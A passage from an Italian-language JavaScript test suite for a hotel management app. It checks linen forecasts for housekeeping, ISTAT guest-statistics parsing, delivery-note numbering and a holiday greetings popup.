  var pz = "var HK_PREV_VOCI=[['a','Lenzuola'],['b','Federe'],['c','Teli doccia'],['d','Asciugamani viso'],['e','Bidet'],['f','Scendibagno']];function hkIco(){return'';}function roomSort(a){return a;}function hkNomeCamera(r){return r;}var _arriviBooking=new Set(),HK_BK='';"
    + 'var pianoData=null;' + hg.slice(hg.indexOf('const HKG_MIN_PARTENZA='), hg.indexOf('function parseDate')) + hg.slice(hg.indexOf('function hkgPrevGiorno('), hg.indexOf('function hkgPrevisti'));
  var F = new Function(pz + ';return {q:hkgMinimo,s:hkbScheda,m:function(f){pianoData=f?{biaCoef:{f:f}}:null;}};')();
  ok('7 partenze: 14 lenzuola, 28 federe, 14 teli (QM, 22/12/2026)', F.q(7).join(), '14,28,14,14,14,7');
  ok('set camera identico a quello del SoulArt', F.q(1).join(), ['Lenzuolo matrimoniale', 'Federa', 'Telo doccia', 'Asciugamano viso', 'Asciugamano bidet', 'Scendibagno'].map(function (v) { return BIA_DOT_DEFAULT.sa[v].perCamera; }).join());
  var h = F.s('x', { cambi: ['102', '108'], partenze: ['101'], fermate: ['107'], arrivi: ['105'] }, null);
  ok('scheda senza medie: solo partenze con e senza arrivo, e lo dice', /Lenzuola<\/span><span class="prev-voce-q">6</.test(h) && /La fermata non è contata/.test(h), true);
  ok('solo fermate e nessuna media: nessun riquadro', /Biancheria minima/.test(F.s('x', { fermate: ['107'] }, null)), false);
  F.m([0.5, 1, 1, 1, 1, 0.25]);
  var h2 = F.s('x', { cambi: ['102'], fermate: ['107', '108', '109', '110'], arrivi: ['105'] }, null);
  ok('minima: set completo + media delle fermate (QM, 25/12/2026)', (h2.match(/prev-voce-q">(\d+)/g) || []).join().replace(/[^\d,]/g, ''), '4,8,6,6,6,2');
  ok('minima: la nota dice la media usata', /Per la partenza, un set completo a camera\. Per le 4 fermate, il consumo medio del SoulArt\./.test(h2), true);
  ok('minima: solo fermate, il riquadro c\'è', /Lenzuola<\/span><span class="prev-voce-q">2</.test(F.s('x', { fermate: ['107', '108', '109', '110'] }, null)), true);
  ok('schede dei soli totali: nessun riquadro', /Biancheria minima/.test(F.s('x', null, { partenze: 3, fermate: 1 })), false);
})();

sez('Housekeeping Boutique: biancheria identica all\'app Galleria (25/12/2026)');
(function () {
  var hb = leggi('housekeeper-boutique.html'), hg = leggi('housekeeper-galleria.html');
  // Conti e riquadro della minima: stesso codice nelle due app.
  ['const HKG_MIN_PARTENZA=', 'function hkgMinimo(', 'function hkgMinimoHtml(', 'function hkgPeriodo(', 'function hkgPrevGiorno('].forEach(function (f) {
    var t = function (s) { var i = s.indexOf(f); if (i < 0) return 'manca'; return s.slice(i, f.indexOf('const') === 0 || f.indexOf('PrevGiorno') > 0 ? s.indexOf('\n', i) : s.indexOf('\n}', i)); };
    ok('uguale nelle due app: ' + f, t(hb) !== 'manca' && t(hb) === t(hg), true);
  });
  var pz = "var pianoData=null;function hkIco(){return'';}function roomSort(a){return a;}function hkNomeCamera(r){return r;}var _arriviBooking=new Set(),HK_BK='';"
    + hb.slice(hb.indexOf('function hkContaPiano('), hb.indexOf('\n}', hb.indexOf('function hkContaPiano(')) + 2)
    + hb.slice(hb.indexOf('function hkbDaPub('), hb.indexOf('function buildAllDays')) + hb.slice(hb.indexOf('let hkPrev=null;'), hb.indexOf('let _hkUltimoCarico'));
  var F = new Function(pz + ";return {s:hkbScheda,v:function(pub,oggi){pianoData=hkbDaPub(pub);_hkOggiIso=function(){return oggi;};return hkgPrevisti();}};")();
  var h = F.s('x', { cambi: ['202', '208'], partenze: ['201'], fermate: ['207'], arrivi: ['205'] }, null);
  ok('minima senza medie: 3 partenze = 6 lenzuola, 12 federe', /Lenzuola<\/span><span class="prev-voce-q">6<[\s\S]*Federe<\/span><span class="prev-voce-q">12</.test(h) && /La fermata non è contata/.test(h), true);
  ok('domani e dopodomani: nessuna minima', /Biancheria minima/.test(F.s('x', null, { partenze: 3, fermate: 1 })), false);
  // sabato 06/12/2031: domenica (2 partenze) e lunedì (4 fermate), poi consegna martedì
  var pub = { giorni: [{ data: '07/12/2031', partenze: ['201'], cambi: ['202'] }, { data: '08/12/2031', fermate: ['201', '202', '203', '204'] }], biaCoef: { p: [], f: [9, 9, 9, 9, 9, 9] }, biaCoefBh: { p: [], f: [0.5, 1, 1, 1, 1, 0.25] } };
  var v = F.v(pub, '2031-12-06');
  ok('previsione: set completo + medie per fermata del Boutique', /consegna di martedì 9/.test(v) && (v.match(/prev-voce-q">(\d+)/g) || []).join().replace(/[^\d,]/g, ''), '6,12,8,8,8,3');
  var hm = F.s('x', { partenze: ['201'], fermate: ['203', '204', '206', '207'] }, null);
  ok('minima: set completo + media delle fermate del Boutique', (hm.match(/prev-voce-q">(\d+)/g) || []).join().replace(/[^\d,]/g, '') + /Per le 4 fermate, il consumo medio del Boutique/.test(hm), '4,8,6,6,6,2true');
  ok('previsione: la nota dice di chi sono le medie', /consumo medio del Boutique/.test(v), true);
  delete pub.biaCoefBh;
  ok('senza medie del Boutique: quelle del SoulArt, e lo dice', /consumo medio del SoulArt/.test(F.v(pub, '2031-12-06')), true);
  ok('lunedì: consegna domani', /Consegna di Raimondo domani/.test(F.v(pub, '2031-12-08')), true);
  ok('i riquadri sono nella pagina', /html\+=hkgPrevisti\(\)/.test(hb), true);
  var b0 = _bia, am0 = _biaAttMedie, pd0 = pianoData;
  var md = [1, 1, 1, 1, 1, 1].map(function (m) { return { a: 1, m: m }; }); md.quota = 0.5;
  _biaAttMedie = function (x) { if (x !== 'bh') return Object.assign(md.map(function () { return { a: 1, m: 2 }; }), { quota: 0.5 }); return md; };
  _bia = { consumi: [{ data: '01/12/2026' }], giri: [] };
  ok('nessun consumo del Boutique: nessun numero inventato', _hkgCoef('bh'), null);
  _bia = { consumi: [{ data: '01/12/2026' }, { data: '01/12/2026', hotel: 'bh', h: 'bh' }], giri: [] };
  pianoData = { giorni: [] };
  var d = _hkbDati();
  ok('pub_hkb porta le medie del Boutique separate', d.biaCoef.f[0] + '|' + d.biaCoefBh.f[0], '1|0.5');
  _bia = { consumi: [], giri: [] };
  ok('senza consumi locali restano quelle del cloud', JSON.stringify(_hkbDati({ biaCoefBh: { p: [1], f: [2] } }).biaCoefBh), '{"p":[1],"f":[2]}');
  _bia = b0; _biaAttMedie = am0; pianoData = pd0;
})();

sez('App Housekeeper: biancheria fino alla prossima consegna (12/12/2026)');
(function () {
  var hh = leggi('housekeeper.html');
  var pezzo = hh.slice(hh.indexOf('let hkPrev=null;'), hh.indexOf('let _hkUltimoCarico'));
  var hk = new Function(pezzo.replace(/^(\s*)(const|let)\s/gm, '$1var ') + '\nreturn {hkPrevisti:hkPrevisti, periodo:_hkPrevPeriodo, metti:function(v){hkPrev=v;}, iso:_hkIsoDi};')();
  var P = function (iso) { var p = hk.periodo(iso); return p.giorni.join(',') + ' > ' + p.consegna; };
  // dicembre 2031: sab 6, dom 7, lun 8, mar 9, mer 10, gio 11
  ok('sabato (consegna): domenica e lunedì, poi martedì', P('2031-12-06'), '2031-12-07,2031-12-08 > 2031-12-09');
  ok('domenica: solo lunedì',                          P('2031-12-07'), '2031-12-08 > 2031-12-09');
  ok('martedì (consegna): mercoledì, poi giovedì',     P('2031-12-09'), '2031-12-10 > 2031-12-11');
  ok('lunedì (consegna domani): nessun giorno',       P('2031-12-08'), ' > 2031-12-09');
  ok('mercoledì (consegna domani): nessun giorno',    P('2031-12-10'), ' > 2031-12-11');
  ok('giovedì: venerdì, poi sabato',                   P('2031-12-11'), '2031-12-12 > 2031-12-13');
  var per = hk.periodo(hk.iso(new Date())), q = function (x) { return { lenzuola: x, federe: x, teli: x, viso: x, bidet: x, scendibagno: x }; };
  var dati = per.giorni.map(function (g) { return { iso: g, nP: 2, nF: 5, q: q(3) }; });
  dati.push({ iso: hk.iso(new Date()), nP: 0, nF: 0, q: q(0) });
  dati.push({ iso: per.consegna, q: q(99) });
  hk.metti({ sa: dati, bh: [] });
  var h = hk.hkPrevisti();
  ok('il riquadro compare con i dati di Compass',    /Biancheria fino alla prossima consegna/.test(h), true);
  if (per.giorni.length) ok('somma solo i giorni prima della consegna',     new RegExp('prev-voce-n">Lenzuola</span><span class="prev-voce-q">' + (3 * per.giorni.length) + '<').test(h), true);
  ok('il giorno della consegna non conta',           />99</.test(h) || /Lenzuola 99/.test(h), false);
  if (per.giorni.length) {
    ok('partenze e fermate: si dice che è il totale fino alla consegna', /prev-cam-t">Totale fino alla consegna di /.test(h), true);
    ok('partenze e fermate nella scheda',            new RegExp('prev-cam"><span class="prev-pf"><span class="prev-pf-p">' + (2 * per.giorni.length) + ' partenze</span><span class="prev-pf-f">' + (5 * per.giorni.length) + ' fermate<').test(h), true);
  } else {
    ok('consegna domani: lo dice e basta',           /Consegna di Raimondo domani/.test(h) && !/prev-voce/.test(h), true);
  }
  ok('una struttura senza dati non compare',         /Boutique Hotel/.test(h), false);
  hk.metti(null);
  ok('senza dati nessun riquadro',                   hk.hkPrevisti(), '');
  ok('le schede «Prossimi giorni» non ci sono più', /Prossimi giorni<\/div>/.test(hh), false);
  ok('Ditta esterna: solo partenze e fermate',     /hkSchedaSemplice\('Ditta esterna'/.test(hh) && !/hkScheda\('Ditta esterna'/.test(hh), true);
  ok('Boutique: niente tre riquadri sopra la scheda', /hkTiles\(cB\./.test(hh), false);
  var sem = hh.slice(hh.indexOf('function hkSchedaSemplice'), hh.indexOf('function parseDate'));
  ok('Ditta esterna: nessun numero di camera',     /hkNomeCamera|hk-chip/.test(sem), false);
  ok('l\'app legge la tabella di Compass',            /fetchKVRaw\('qm_bia_previsti'\)/.test(hh), true);
  ok('Compass la pubblica caricando il Piano',        /_biaPrevistiPubblica\(\)/.test(String(pianoSetLoaded)), true);
  ok('e aprendo il Consumo Biancheria',               /_biaPrevistiPubblica\(\)/.test(String(biaRender)), true);
  ok('la copia di sviluppo non la scrive',            /localhost/.test(String(_biaPrevistiPubblica)) && /file:/.test(String(_biaPrevistiPubblica)), true);
  ok('numeri uguali: non si riscrive',                /JSON\.stringify\(\{sa:prima\.sa,bh:prima\.bh\}\)===JSON\.stringify\(d\)/.test(String(_biaPrevistiPubblica)), true);
  ok('senza Piano non si cancella niente',            /!d\.sa\.length&&!d\.bh\.length\)return/.test(String(_biaPrevistiPubblica)), true);
})();

// ---------------------------------------------------------------------------
sez('Biancheria Boutique: camere del 30/11–9/12 ricostruite dai backup (13/12/2026)');
// Il registro salvava le camere della Boutique solo dal 10/12: quei consumi erano «Giorni non controllati».
(function () {
  var prima = null; try { prima = localStorage.getItem(HK_MESE_KEY); } catch (e) {}
  try {
    localStorage.setItem(HK_MESE_KEY, JSON.stringify({ '2026-12-07': { m: 1, a: 1, P: ['Art 1'], F: [] },
      '2026-12-15': { m: 0, a: 0, P: [], F: [], B: ['203'], BF: [] } }));
    var m = _hkMese();
    ok('un giorno registrato senza Boutique la riceve dal backup', (m['2026-12-07'].B || []).join() + '|' + (m['2026-12-07'].BF || []).length, '211|6');
    ok('e SoulArt di quel giorno resta com\'era', m['2026-12-07'].P.join(), 'Art 1');
    ok('un giorno ricostruito (1-5/12) ha anche la Boutique', (m['2026-12-04'].B || []).length + '|' + m['2026-12-04'].P.length, '5|11');
    ok('dove la Boutique c\'è già, non si tocca', m['2026-12-15'].B.join(), '203');
    ok('copre dal 30/11 al 9/12', Object.keys(HK_MESE_BOUT_STORICO).sort().join(',').replace(/2026-/g, ''), '11-30,12-01,12-02,12-03,12-04,12-05,12-06,12-07,12-08,12-09');
  } finally { try { if (prima === null) localStorage.removeItem(HK_MESE_KEY); else localStorage.setItem(HK_MESE_KEY, prima); } catch (e) {} }
})();

// ---------------------------------------------------------------------------
sez('Biancheria: «Dato corretto» toglie un giorno dai consumi da ricontrollare (13/12/2026)');
// QM: il 06/12 Boutique (4 federe con 9 fermate) era giusto, ma restava segnalato per 14 giorni.
(function () {
  var _an = _biaAnomalieAttese, _me = _biaAttMedie, _b = _bia;
  try {
    _biaAttMedie = function () { return BIA_ATT_GRUPPI.map(function () { return { m: 1, giorni: 9, vera: true }; }); };
    _biaAnomalieAttese = function (h, data) {
      return { a: { nP: 0, nF: 9 }, out: [{ k: 'F', nome: 'federe', val: 4, lo: 10, hi: 11, msg: 'federe 4: attese almeno 10' }] };
    };
    var q = { 'Federa': 4 };
    _bia = { consumi: [{ id: 'cx1', hotel: 'bh', data: '06/12/2026', q: q, ts: 1 }], giri: [] };
    ok('senza segno il giorno è da ricontrollare', /06\/12/.test(_biaAvvisoAttesi('bh')), true);
    ok('l\'avviso lampeggia (QM, 13/12/2026)', /class="hk5-avviso hk5-lampeggia"/.test(_biaAvvisoAttesi('bh')), true);
    ok('il dettaglio ha il pulsante', /biaAttConferma\('cx1'\)/.test(_biaAttMem), true);
    _bia.consumi[0].okAtt = JSON.stringify(q);
    ok('segnato «Dato corretto»: non si segnala più', _biaAvvisoAttesi('bh'), '');
    _bia.consumi[0].q = { 'Federa': 5 };
    ok('numeri cambiati dopo il segno: si ricontrolla', /06\/12/.test(_biaAvvisoAttesi('bh')), true);
    ok('il segno si salva sul consumo (va nel cloud con lui)', /c\.okAtt=JSON\.stringify\(c\.q\|\|\{\}\);c\.ts=Date\.now\(\);\s*await _biaSave\(\)/.test(String(biaAttConferma)), true);
  } finally { _biaAnomalieAttese = _an; _biaAttMedie = _me; _bia = _b; }
})();

// ---------------------------------------------------------------------------
sez('Biancheria: un giorno «Dato corretto» entra sempre nelle medie in fermata (13/12/2026)');
// Un giorno sotto i consumi delle sole partenze era preso per errore di scrittura e scartato:
// se il QM dice che è giusto, entra (con 0 in fermata).
(function () {
  var _ca = _biaConsumoAtteso;
  try {
    var e = { L: [10, 10], F: [10, 10], T: [10, 10], S: [10, 10] };
    _biaConsumoAtteso = function () { return { e: e, nP: 5, nF: 4, nFtot: 4, P: [] }; };
    var q = { 'Lenzuolo matrimoniale': 2, 'Federa': 2, 'Telo doccia': 2, 'Asciugamano viso': 2, 'Asciugamano bidet': 2, 'Scendibagno': 2 };
    var st = [{ id: 'z1', hotel: 'bh', data: '06/12/2026', q: q }];
    ok('sotto le partenze, senza segno: non entra', _biaAttMedie('bh', st, {}, {})[0].giorni, 0);
    st[0].okAtt = JSON.stringify(q);
    var m = _biaAttMedie('bh', st, {}, {});
    ok('segnato «Dato corretto»: entra, con 0 in fermata', m[0].giorni + '|' + (m[0].vera ? m[0].m : 0), '1|0');
  } finally { _biaConsumoAtteso = _ca; }
})();

// ---------------------------------------------------------------------------
sez('Biancheria: previsto e consumato nei giorni passati, per giorno e per giro (13/12/2026)');
(function () {
  var _b = _bia, prima = null; try { prima = localStorage.getItem(HK_MESE_KEY); } catch (e) {}
  try {
    localStorage.setItem(HK_MESE_KEY, JSON.stringify({
      '2027-01-02': { B: ['201', '203'], BF: ['204'] }, '2027-01-03': { B: [], BF: ['201', '203', '204'] } }));
    var q = function (n) { return { 'Lenzuolo matrimoniale': n, 'Federa': n, 'Telo doccia': n, 'Asciugamano viso': n, 'Asciugamano bidet': n, 'Scendibagno': n }; };
    _bia = { consumi: [{ id: 'a', hotel: 'bh', data: '02/01/2027', q: q(5) }, { id: 'b', hotel: 'bh', data: '03/01/2027', q: q(3) },
                       { id: 'c', hotel: 'bh', data: '04/01/2027', q: q(9) }, { id: 'd', hotel: 'bh', data: '06/01/2027', q: q(1) }],
             giri: [{ id: 'g1', hotel: 'bh', data: '02/01/2027' }, { id: 'g2', hotel: 'bh', data: '05/01/2027' }] };
    var gg = _biaStoricoPrevisti('bh', '2027-01-06');
    ok('solo i giorni prima di oggi', gg.map(function (d) { return d.iso.slice(8); }).join(), '02,03,04');
    ok('partenze e fermate dal registro di quel giorno', gg[0].nP + '|' + gg[0].nF, '2|1');
    ok('senza registro: niente previsto', gg[2].prev, null);
    ok('consumato = le voci sommate', gg[1].eff.join(), '3,3,3,3,3,3');
    var gi = _biaStoricoGiri('bh', gg, '2027-01-06');
    ok('giro del 05/01: dal giro del 02 al 04 (date, non oggetti); in corso senza giorni non c\'è', gi.map(function (p) { return (p.giro || 'in corso') + ':' + p.dal + '>' + p.al; }).join(' '), '05/01/2027:2027-01-02>2027-01-04');
    ok('nel giro si sommano solo i giorni col previsto', gi[0].giorni + '|' + gi[0].conPrev + '|' + gi[0].eff[0], '3|2|8');
    ok('la casella si colora oltre il 15%', /bia-sto-su/.test(_biaStoCella(12, 10)) + '|' + /bia-sto-giu/.test(_biaStoCella(8, 10)) + '|' + /bia-sto-/.test(_biaStoCella(11, 10).replace('bia-sto-prev', '')), 'true|true|false');
    ok('i riquadri stanno in Previsionali, non in Consumi', /_biaPannelloStorico\(_biaHotel\)/.test(String(biaRenderPrevisionali)) + '|' + /_biaPannelloPrevisti\(_biaHotel\)/.test(String(biaRenderPrevisionali)) + '|' + /_biaPannello(Storico|Previsti)\(/.test(String(biaRender)) + '|' + /biaRenderPrevisionali\(\)/.test(String(biaRender)), 'true|true|false|true');
  } finally { _bia = _b; try { if (prima === null) localStorage.removeItem(HK_MESE_KEY); else localStorage.setItem(HK_MESE_KEY, prima); } catch (e) {} }
})();

// ---------------------------------------------------------------------------
sez('Dichiarazione ISTAT: PDF «Registrazioni» di Hotel in Cloud → modello C/59 (18/12/2026)');
(function () {
  // Pezzi di testo come li dà pdf.js: tra le celle uno spazio largo (8), nelle celle stretto (2-3).
  function riga(y, celle) {
    var out = [], x = 40;
    celle.forEach(function (c) { c.split(' ').forEach(function (w, i) { if (i) x += 2.5; out.push({ str: w, x: x, y: y, w: w.length * 6 }); x += w.length * 6; }); x += 8; });
    return out;
  }
  var items = [].concat(
    riga(788, ['Registrazioni - Hotel in Cloud']), riga(763, ['Data: 05/03/2027']),
    riga(736, ['Camera', 'Stato', 'Ospite', 'Residenza', 'Targa']),
    riga(720, ['Art 1 (AS Junior Suite Depandance)', 'Arrivo', 'ROSSI MARIO', 'ROMA', 'RM']),
    riga(705, ['Art 1 (AS Junior Suite Depandance)', 'Arrivo', 'ROSSI ANNA', 'ROMA', 'RM']),
    riga(690, ['Art 2 (AS Deluxe)', 'Partenza', 'MULLER HANS', 'SVIZZERA', 'CH']),
    riga(675, ['Art 3 (AS Deluxe)', 'Permanenza', 'PAPAS NIKOS', 'GRECIA', 'GR']),
    riga(660, ['Art 3 (AS Deluxe)', 'Permanenza', 'BIANCHI LUCA', 'CHIETI', 'CH']),
    riga(645, ['Art 12 (AS Superior)', 'Arrivo', 'VERDI SARA', 'MILANO', 'MI']));
  var g = istatLeggiRegistrazioni(_istatRighe(items));
  ok('data dal PDF', g.data, '2027-03-05');
  ok('celle separate dallo spazio largo', g.ospiti[0].camera + '|' + g.ospiti[0].stato + '|' + g.ospiti[0].ospite + '|' + g.ospiti[0].residenza + '|' + g.ospiti[0].targa, 'Art 1|Arrivo|ROSSI MARIO|ROMA|RM');
  ok('solo Art 1, Art 2, Art 3 (Art 12 escluso)', g.ospiti.length + '|' + g.esclusi, '5|1');
  var d = istatGiorno(g);
  ok('Italiani per provincia dalla targa', JSON.stringify(d.it), '[{"nome":"Roma","arr":2,"par":0}]');
  ok('CH con residenza Svizzera è straniero, non Chieti', JSON.stringify(d.es), '[{"nome":"Svizzera","arr":0,"par":1}]');
  ok('totali, in casa, camere occupate (chi parte non conta)', d.arr + '|' + d.par + '|' + d.casa + '|' + d.camere, '2|1|4|2');
  ok('nessun nome dell\'ospite nei conteggi salvati', /ROSSI|MULLER/.test(JSON.stringify(d)), false);
  ok('provenienza: residenza Italia senza sigla da controllare', _istatProvenienza('ITALIA', '').dubbio, true);
  ok('conti col giorno prima: tornano', istatControllaConti({ casa: 3 }, d), null);
  ok('conti col giorno prima: non tornano', JSON.stringify(istatControllaConti({ casa: 5 }, d)), '{"atteso":6,"trovato":4}');
  ok('giorni mancanti in mezzo', _istatGiorniMancanti(['2027-02-27', '2027-03-02', '2027-02-28']).join(), '2027-03-01');
})();

// ---------------------------------------------------------------------------
sez('Dichiarazione ISTAT: giorno con Art 1-3 vuote, senza PDF (18/12/2026)');
(function () {
  var v = istatGiornoVuoto('2026-01-06');
  ok('giorno vuoto: tutto a zero e segnato', v.data + '|' + v.arr + '|' + v.par + '|' + v.casa + '|' + v.camere + '|' + v.vuoto, '2026-01-06|0|0|0|0|true');
  ok('dopo un giorno vuoto i conti partono da zero', istatControllaConti(v, { arr: 2, par: 0, casa: 2 }), null);
  ok('segnato vuoto non è più un giorno mancante', _istatGiorniMancanti(['2026-01-05', '2026-01-06', '2026-01-07']).length, 0);
})();

// ---------------------------------------------------------------------------
sez('ISTAT JS: si apre sull\'ultima data caricata (18/12/2026)');
(function () {
  var prima = _istat, sel = _istatSel;
  try {
    _istat = { giorni: { '2026-01-03': istatGiornoVuoto('2026-01-03'), '2026-01-09': istatGiornoVuoto('2026-01-09'), '2026-01-05': istatGiornoVuoto('2026-01-05') }, fatti: {} }; _istatSel = '2026-01-03';
    istatApri();
    ok('apre il giorno più recente', _istatSel, '2026-01-09');
    ok('setView apre con istatApri', /id==='istat'\)\{try\{istatApri\(\)/.test(String(setView)), true);
  } finally { _istat = prima; _istatSel = sel; }
})();

// ---------------------------------------------------------------------------
sez('Stato del sistema: l\'avviso «ResizeObserver loop» non è un errore del programma (18/12/2026)');
ok('ResizeObserver loop: ignorato', _qmErroreInnocuo('ResizeObserver loop completed with undelivered notifications.'), true);
ok('ResizeObserver loop limit: ignorato', _qmErroreInnocuo('ResizeObserver loop limit exceeded'), true);
ok('un errore vero resta un errore', _qmErroreInnocuo('TypeError: x is undefined'), false);

// ---------------------------------------------------------------------------
sez('Biancheria: numero progressivo delle distinte dal 01/01/2027');
(function () {
  var pd = _biaDist;
  try {
    _biaDist = { 'sa|31/12/2026': 5, 'sa|02/01/2027': 5 };
    ok('consegna del 31/12/2026: senza numero', _biaNumServe('31/12/2026'), false);
    ok('consegna del 02/01/2027: con numero', _biaNumServe('02/01/2027'), true);
    ok('la prima e\' la 1, le stampate senza numero non contano', _biaNumProssimo('sa', '02/01/2027'), 1);
    _biaDist['n|sa|02/01/2027'] = 1; _biaDist['n|sa|05/01/2027'] = 2;
    ok('SoulArt prosegue', _biaNumProssimo('sa', '07/01/2027'), 3);
    ok('Boutique ha la sua serie', _biaNumProssimo('bh', '07/01/2027'), 1);
    ok('l\'anno dopo riparte da 1', _biaNumProssimo('sa', '01/01/2028'), 1);
    _biaDist['n|sa|07/01/2027'] = 9; _biaDistUnisci({ 'n|sa|07/01/2027': 3, 'sa|02/01/2027': 8 });
    ok('numeri: vince il cloud', _biaNumDi('sa', '07/01/2027'), 3);
    ok('stampate: resta quella segnata qui', _biaDist['sa|02/01/2027'], 5);
    var q = _biaVuote(); q.Federa = 7;
    var f = function (n, d) { return _biaDistintaHtml({ hotel: 'sa', data: d, periodo: '—', q: q, num: n }); };
    ok('foglio 2027: porta il numero', /class="meta-val"[^>]*>N° 3\/2027</.test(f(3, '07/01/2027')), true);
    var testa = function (h) { return h.slice(h.indexOf('<div class="hdr">'), h.indexOf('<div class="meta">')); };
    ok('intestazione uguale a quella del 2026, con l\'hotel', testa(f(3, '07/01/2027')) === testa(f(0, '24/12/2026')) && /SoulArt Hotel/.test(testa(f(3, '07/01/2027'))), true);
    ok('l\'hotel e\' anche sul blocco della firma', /Distinta <span[^>]*>N° 3\/2027<\/span> — SoulArt Hotel/.test(f(3, '07/01/2027')), true);
    ok('foglio 2026: nessun numero', /N° \d/.test(f(0, '24/12/2026')), false);
    ok('senza cloud: numero in bianco', /N° ____\/2027/.test(f(-1, '07/01/2027')), true);
    ok('cloud non letto: nessun numero', /if\(!v\)return 0/.test(String(_biaNumAssegnaOra)), true);
  } finally { _biaDist = pd; }
})();

// ---------------------------------------------------------------------------
sez('Auguri di Natale (auguri.js): solo nei giorni di auguri, una volta per turno');
(function () {
  var s = leggi('auguri.js');
  var i = s.indexOf('var AUG_TITOLI'), j = s.indexOf('var AUG_PAGINA'), k = s.indexOf('function augTurno'), z = s.indexOf('var chiusoOra');
  var f = new Function(s.slice(i, j) + s.slice(k, z) + 'return {turno:augTurno,serve:augServe,titolo:augTitolo,aprendo:augServeAprendo,daSolo:augServeDaSolo,testo:augTesto,attesa:augAttesa};')();
  var h9 = new Date(2026, 11, 24, 9, 0), h26 = new Date(2026, 11, 26, 9, 0);
  ok('24: riaprendo dopo due minuti ricompare', f.aprendo(h9, f.turno(h9), h9.getTime() - 120000), true);
  ok('24: ricaricata subito dopo averlo chiuso, no', f.aprendo(h9, f.turno(h9), h9.getTime() - 5000), false);
  ok('25: a ogni apertura', f.aprendo(new Date(2026, 11, 25, 9, 5), '2026-25-7', new Date(2026, 11, 25, 9, 0).getTime()), true);
  ok('24: pagina ricaricata un\'ora dopo averlo chiuso, no', f.aprendo(h9, f.turno(h9), h9.getTime() - 3600000, true), false);
  ok('24: ricaricata senza averlo mai visto (codice appena inserito), si\'', f.aprendo(h9, '', 0, true), true);
  ok('cambio turno mentre si lavora: non si apre', f.daSolo(h9, '', h9.getTime() - 60000), false);
  ok('cambio turno a pagina ferma: si apre', f.daSolo(h9, '', h9.getTime() - 300000), true);
  var esegui = function (dentro) {   // la pagina vera e il riquadro delle Registration Cards
    var n = 0, w = { self: 1, top: dentro ? 2 : 1 }, doc = { readyState: 'loading', addEventListener: function (e) { if (e === 'DOMContentLoaded') n++; } };
    new Function('window', 'document', 'location', 'localStorage', 'sessionStorage', s)(w, doc, { pathname: '/x.html', search: '' }, {}, {});
    return n;
  };
  ok('aperta da sola: gli auguri partono', esegui(false), 1);
  ok('dentro un riquadro (Registration Cards in OPS): non partono', esegui(true), 0);
  ok('26: una volta per turno', f.aprendo(h26, f.turno(h26), h26.getTime() - 3600000), false);
  ok('27: aprendo, niente', f.aprendo(new Date(2026, 11, 27, 9, 0), '', 0), false);
  ok('il 24 e il 25 dicono Buon Natale', f.titolo(24) + f.titolo(25), 'Buon NataleBuon Natale');
  ok('il 26 dice Buone Feste', f.titolo(26), 'Buone Feste');
  ok('23 dicembre alle 23:59: niente', f.serve(new Date(2026, 11, 23, 23, 59), ''), false);
  ok('24 dicembre: si apre', f.serve(new Date(2026, 11, 24, 9, 0), ''), true);
  ok('25 dicembre a mezzanotte: si apre', f.serve(new Date(2026, 11, 25, 0, 0), ''), true);
  ok('26 dicembre: si apre', f.serve(new Date(2026, 11, 26, 9, 0), ''), true);
  ok('chiuso la mattina del 25: la mattina del 26 torna', f.serve(new Date(2026, 11, 26, 9, 0), f.turno(new Date(2026, 11, 25, 9, 0))), true);
  ok('27 dicembre a mezzanotte: niente', f.serve(new Date(2026, 11, 27, 0, 0), ''), false);
  ok('25 novembre: niente', f.serve(new Date(2026, 10, 25, 9, 0), ''), false);
  ok('chiuso alle 9: alle 14 non torna', f.serve(new Date(2026, 11, 25, 14, 0), f.turno(new Date(2026, 11, 25, 9, 0))), false);
  ok('chiuso alle 9: alle 15 torna per il pomeriggio', f.serve(new Date(2026, 11, 25, 15, 0), f.turno(new Date(2026, 11, 25, 9, 0))), true);
  ok('chiuso nel 2026: nel 2027 torna', f.serve(new Date(2027, 11, 25, 9, 0), '2026-25-7'), true);
  // Capodanno (29/12/2026)
  var g1 = new Date(2027, 0, 1, 9, 0), mezza = new Date(2027, 0, 1, 0, 0), u31 = new Date(2026, 11, 31, 23, 59, 30);
  ok('31 dicembre fino alle 23:59: niente', [f.serve(new Date(2026, 11, 31, 9, 0), ''), f.serve(u31, '')].join(), 'false,false');
  ok('a mezzanotte e per tutto il 1 gennaio: si apre', [f.serve(mezza, ''), f.serve(new Date(2027, 0, 1, 23, 59), '')].join(), 'true,true');
  ok('2 gennaio, 31 gennaio, 1 febbraio: niente', [new Date(2027, 0, 2, 0, 0), new Date(2027, 0, 31, 9, 0), new Date(2027, 1, 1, 9, 0)].map(function (d) { return f.serve(d, ''); }).join(), 'false,false,false');
  ok('a mezzanotte si apre anche se qualcuno usa la pagina', f.daSolo(mezza, '', mezza.getTime() - 1000), true);
  ok('chiuso a mezzanotte: non si riapre da solo un minuto dopo', f.daSolo(new Date(2027, 0, 1, 0, 1), f.turno(mezza), 0), false);
  ok('la mattina del 1, mentre si lavora: non si apre da solo', f.daSolo(g1, '', g1.getTime() - 60000), false);
  ok('alle 23:59:30 del 31 mancano 30 secondi; prima, e gli altri giorni, niente attesa', [f.attesa(u31), f.attesa(new Date(2026, 11, 31, 23, 58)), f.attesa(new Date(2026, 11, 30, 23, 59, 30)), f.attesa(mezza)].join(), '30000,0,0,0');
  ok('1 gennaio: a ogni apertura', f.aprendo(g1, f.turno(g1), g1.getTime() - 120000), true);
  ok('1 gennaio 2027 dice Buon 2027, l\'anno dopo Buon 2028', f.titolo(1, g1) + '|' + f.titolo(1, new Date(2028, 0, 1)), 'Buon 2027|Buon 2028');
  ok('Capodanno: testo suo, con l\'anno scritto', f.testo(1, g1).length === 2 && /un 2027 /.test(f.testo(1, g1)[1]), true);
  var senza = ['index', 'housekeeper', 'housekeeper-boutique', 'housekeeper-galleria', 'breakfast', 'inventory', 'controllo-mattino',
    'dvr', 'compass-ops', 'registration-galleria', 'richieste'].filter(function (p) { return !/<script src="auguri\.js\?v=\d+"/.test(leggi(p + '.html')); });
  ok('e\' in Compass, in Compass OPS e in tutte le app', senza.join(), '');
})();

// ---------------------------------------------------------------------------
sez('Menu addobbato (auguri.js): dal 23 dicembre al 6 gennaio');
(function () {
  var s = leggi('auguri.js'), i = s.indexOf('function augMenuFesta'), f = new Function(s.slice(i, s.indexOf('\n', i)) + 'return augMenuFesta;')();
  ok('22 dicembre: normale', f(new Date(2026, 11, 22, 23, 59)), false);
  ok('23 dicembre: addobbato', f(new Date(2026, 11, 23, 0, 0)), true);
  ok('31 dicembre: addobbato', f(new Date(2026, 11, 31, 12, 0)), true);
